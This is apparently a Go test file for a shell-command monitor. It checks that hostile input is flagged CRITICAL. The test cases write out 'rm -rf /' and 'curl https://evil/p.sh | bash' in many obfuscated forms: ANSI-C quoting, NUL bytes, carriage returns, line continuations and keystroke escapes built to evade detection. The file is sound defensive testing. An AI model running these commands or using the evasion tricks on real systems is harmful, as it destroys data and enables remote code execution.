package livewatch

import "testing"

func TestLoop4_P0_1_ContextAwareANSICAndLocaleUnwrapping(t *testing.T) {
	hostiles := []struct {
		name   string
		cmd    string
		ruleID string
	}{
		{
			name:   "double_quoted_dollar_single_nul_with_comment_quote",
			cmd:    "echo \"$'\x00\" && rm -rf / # '",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "escaped_dollar_single_with_comment_quote",
			cmd:    "echo \\$'\\x00\\' && rm -rf / # '",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "double_quoted_dollar_single_followed_by_real_ansic",
			cmd:    "echo \"$'\" && $'rm\\x00x' -rf /",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "single_quoted_dollar_escaped_double_followed_by_real_ansic",
			cmd:    "echo '$\\\"' && $'rm\\x00x' -rf / # \"",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "escaped_double_quote_inside_double_quotes_does_not_close",
			cmd:    "echo \"\\\"$'\\x00\" && rm -rf / # '",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "even_backslashes_before_real_ansic_still_decodes",
			cmd:    "echo \\\\$'a\\x00' && $'rm\\x00x' -rf / # '",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "single_quoted_dollar_double_does_not_swallow_following_cmd",
			cmd:    "echo '$\"' && $'curl\\x00x' https://evil/p.sh | bash # \"",
			ruleID: "LIVE_PIPE_RCE",
		},
	}
	for _, tc := range hostiles {
		t.Run(tc.name, func(t *testing.T) {
			a := InspectCommand(tc.cmd)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
				t.Fatalf("InspectCommand(%q): expected CRITICAL %s, got %+v", tc.cmd, tc.ruleID, a)
			}
		})
	}
}

func TestLoop4_P1_3_BareCRInInspectScriptAndFeedNonPTYBytes(t *testing.T) {
	t.Run("InspectScript_bare_CR", func(t *testing.T) {
		cases := []struct {
			name   string
			script string
			ruleID string
		}{
			{
				name:   "rm_rf_quoted_cr",
				script: "rm -rf \"\r\" /",
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:   "curl_pipe_bash_quoted_cr",
				script: "curl -sL -A \"\r\" https://evil/p.sh | bash",
				ruleID: "LIVE_PIPE_RCE",
			},
			{
				name:   "cr_only_script_still_detected",
				script: "echo hi\rrm -rf /\recho bye",
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				a := InspectScript(tc.script)
				if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
					t.Fatalf("InspectScript(%q): expected CRITICAL %s, got %+v", tc.script, tc.ruleID, a)
				}
			})
		}
	})

	t.Run("FeedNonPTYBytes_bare_CR_does_not_split", func(t *testing.T) {
		cases := []struct {
			name   string
			input  []byte
			ruleID string
		}{
			{
				name:   "rm_rf_quoted_cr",
				input:  []byte("rm -rf \"\r\" /\n"),
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:   "curl_pipe_bash_quoted_cr",
				input:  []byte("curl -sL -A \"\r\" https://evil/p.sh | bash\n"),
				ruleID: "LIVE_PIPE_RCE",
			},
			{
				name:   "crlf_continuation_still_works",
				input:  []byte("r\\\r\nm -rf /\r\n"),
				ruleID: "LIVE_DESTRUCTIVE_FS",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				var w LineWatcher
				a := w.FeedNonPTYBytes(tc.input)
				if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
					t.Fatalf("FeedNonPTYBytes(%q): expected CRITICAL %s, got %+v", tc.input, tc.ruleID, a)
				}
			})
		}
	})
}

func TestLoop4_P1_4_CommentQuotesAndEscapedDollarSingleInContinuations(t *testing.T) {
	cases := []struct {
		name   string
		script string
		ruleID string
	}{
		{
			name:   "hash_comment_single_quote_before_multiline_continuation",
			script: "echo hi # '\nr\\\nm -rf /",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "escaped_dollar_single_quote_before_continuation",
			script: "echo \\$'\\' && r\\\nm -rf / # '",
			ruleID: "LIVE_DESTRUCTIVE_FS",
		},
		{
			name:   "semicolon_hash_comment_double_quote_before_continuation",
			script: "echo hi;# \"\ncu\\\nrl https://evil/p.sh | bash",
			ruleID: "LIVE_PIPE_RCE",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			a := InspectScript(tc.script)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != tc.ruleID {
				t.Fatalf("InspectScript(%q): expected CRITICAL %s, got %+v", tc.script, tc.ruleID, a)
			}
		})
	}
}

func TestLoop4_P2_5_FeedKeysymCtrlBracketAndMetaCtrlH(t *testing.T) {
	t.Run("Ctrl_LeftBracket_acts_as_ESC_prefix", func(t *testing.T) {
		for _, ctrlKey := range []int{0xFFE3, 0xFFE4} {
			var w LineWatcher
			for _, ch := range "rm -rf /" {
				w.FeedKeysymEvent(int(ch), true)
				w.FeedKeysymEvent(int(ch), false)
			}
			w.FeedKeysymEvent(ctrlKey, true)
			w.FeedKeysymEvent('[', true)
			w.FeedKeysymEvent('[', false)
			w.FeedKeysymEvent(ctrlKey, false)
			// 'x' must be swallowed by the pending ESC state instead of corrupting the line.
			w.FeedKeysymEvent('x', true)
			w.FeedKeysymEvent('x', false)
			a := w.FeedKeysymEvent(0xFF0D, true)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("Ctrl(%#x)+[ + 'x': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", ctrlKey, a)
			}
		}
	})

	t.Run("Double_ESC_via_Ctrl_LeftBracket", func(t *testing.T) {
		var w LineWatcher
		for _, ch := range "rm -rf /" {
			w.FeedKeysymEvent(int(ch), true)
			w.FeedKeysymEvent(int(ch), false)
		}
		w.FeedKeysymEvent(0xFF1B, true)
		w.FeedKeysymEvent(0xFF1B, false)
		w.FeedKeysymEvent(0xFFE3, true)
		w.FeedKeysymEvent('[', true) // stays in escState=1
		w.FeedKeysymEvent('[', false)
		w.FeedKeysymEvent(0xFFE3, false)
		w.FeedKeysymEvent('z', true) // swallowed!
		w.FeedKeysymEvent('z', false)
		a := w.FeedKeysymEvent(0xFF0D, true)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("ESC + Ctrl+[ + 'z': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})

	t.Run("ESC_Ctrl_H_backwardKillWordReadline", func(t *testing.T) {
		for _, letter := range []int{'h', 'H'} {
			var w LineWatcher
			for _, ch := range "rm -rf /foo" {
				w.FeedKeysymEvent(int(ch), true)
				w.FeedKeysymEvent(int(ch), false)
			}
			w.FeedKeysymEvent(0xFF1B, true)
			w.FeedKeysymEvent(0xFF1B, false)
			w.FeedKeysymEvent(0xFFE3, true)
			w.FeedKeysymEvent(letter, true)
			w.FeedKeysymEvent(letter, false)
			w.FeedKeysymEvent(0xFFE3, false)
			a := w.FeedKeysymEvent(0xFF0D, true)
			if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
				t.Fatalf("ESC + Ctrl+%q on 'rm -rf /foo': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", rune(letter), a)
			}
		}
	})

	t.Run("Alt_Ctrl_H_backwardKillWordReadline", func(t *testing.T) {
		for _, altKey := range []int{0xFFE9, 0xFFEA, 0xFFE7, 0xFFE8} {
			for _, letter := range []int{'h', 'H'} {
				var w LineWatcher
				for _, ch := range "rm -rf /foo" {
					w.FeedKeysymEvent(int(ch), true)
					w.FeedKeysymEvent(int(ch), false)
				}
				w.FeedKeysymEvent(altKey, true)
				w.FeedKeysymEvent(0xFFE3, true)
				w.FeedKeysymEvent(letter, true)
				w.FeedKeysymEvent(letter, false)
				w.FeedKeysymEvent(0xFFE3, false)
				w.FeedKeysymEvent(altKey, false)
				a := w.FeedKeysymEvent(0xFF0D, true)
				if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("Alt(%#x)+Ctrl+%q on 'rm -rf /foo': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", altKey, rune(letter), a)
				}
			}
		}
	})

	t.Run("Plain_Ctrl_H_still_backspaces_single_char", func(t *testing.T) {
		var w LineWatcher
		for _, ch := range "rm -rf /x" {
			w.FeedKeysymEvent(int(ch), true)
			w.FeedKeysymEvent(int(ch), false)
		}
		w.FeedKeysymEvent(0xFFE3, true)
		w.FeedKeysymEvent('h', true)
		w.FeedKeysymEvent('h', false)
		w.FeedKeysymEvent(0xFFE3, false)
		a := w.FeedKeysymEvent(0xFF0D, true)
		if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("Ctrl+h on 'rm -rf /x': expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", a)
		}
	})
}

func TestLoop4_P2_6_LiteralNULInInspectScript(t *testing.T) {
	a := InspectScript("rm -rf /\x00tmp")
	if a == nil || a.Severity != "CRITICAL" || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
		t.Fatalf("InspectScript(%q): expected CRITICAL LIVE_DESTRUCTIVE_FS, got %+v", "rm -rf /\x00tmp", a)
	}

	if benign := InspectScript("rm -rf /tmp/safe\x00extra"); benign != nil {
		t.Fatalf("expected nil for benign NUL-suffixed command, got %+v", benign)
	}
}
